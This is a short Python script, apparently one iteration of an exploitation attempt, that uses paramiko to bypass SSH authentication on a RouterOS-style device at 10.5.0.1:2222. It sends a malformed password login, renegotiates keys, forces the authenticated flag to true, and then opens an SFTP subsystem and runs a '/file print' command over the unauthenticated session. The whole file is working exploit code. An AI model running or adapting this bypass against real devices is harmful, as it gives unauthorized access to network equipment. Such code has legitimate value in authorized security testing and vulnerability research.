#!/usr/bin/env python3
# i004: try SFTP subsystem over the bypassed transport, then proper RouterOS
# file-write syntax discovery. READ-ONLY / no config change.
import socket, time, re, sys
import paramiko

HOST, PORT = "10.5.0.1", 2222

def make_transport():
    s = socket.create_connection((HOST, PORT), timeout=10)
    t = paramiko.Transport(s)
    t.banner_timeout = t.auth_timeout = t.channel_timeout = 10
    t.completion_event = None
    t.start_client(timeout=10)
    return t

def bypass(t):
    try:
        t.auth_password("-2", "x")
    except Exception:
        pass
    t.renegotiate_keys()
    try:
        t.is_authenticated = lambda: True
    except Exception:
        pass

print("[1] open transport, bypass")
t = make_transport()
bypass(t)
print("    is_authenticated:", t.is_authenticated())

# Try the sftp subsystem over this transport
print("[2] open_session + invoke_subsystem('sftp')")
try:
    ch = t.open_session(timeout=10)
    print("    session open:", ch)
    try:
        ch.invoke_subsystem("sftp")
        time.sleep(1.0)
        # send sftp init packet (SSH_FXP_INIT = 1)
        pkt = b"\x00\x00\x00\x05\x01\x00\x00\x00\x03"
        ch.send(pkt)
        time.sleep(1.0)
        data = b""
        while ch.recv_ready():
            data += ch.recv(65536)
        print("    sftp reply:", repr(data[:200]))
    except Exception as e:
        print("    invoke_subsystem error:", type(e).__name__, e)
except Exception as e:
    print("    open_session error:", type(e).__name__, e)
t.close()

# Try exec_command('sftp-server') / scp
print("[3] exec_command('/file print') over bypassed transport")
t = make_transport()
bypass(t)
try:
    ch = t.open_session(timeout=10)
    ch.exec_command("/file print")
    time.sleep(2.0)
    out = b""
    while ch.recv_ready():
        out += ch.recv(65536)
    print("    exec out:", repr(out[:400]))
    while ch.recv_stderr_ready():
        print("    stderr:", repr(ch.recv_stderr(65536)))
except Exception as e:
    print("    exec error:", type(e).__name__, e)
t.close()
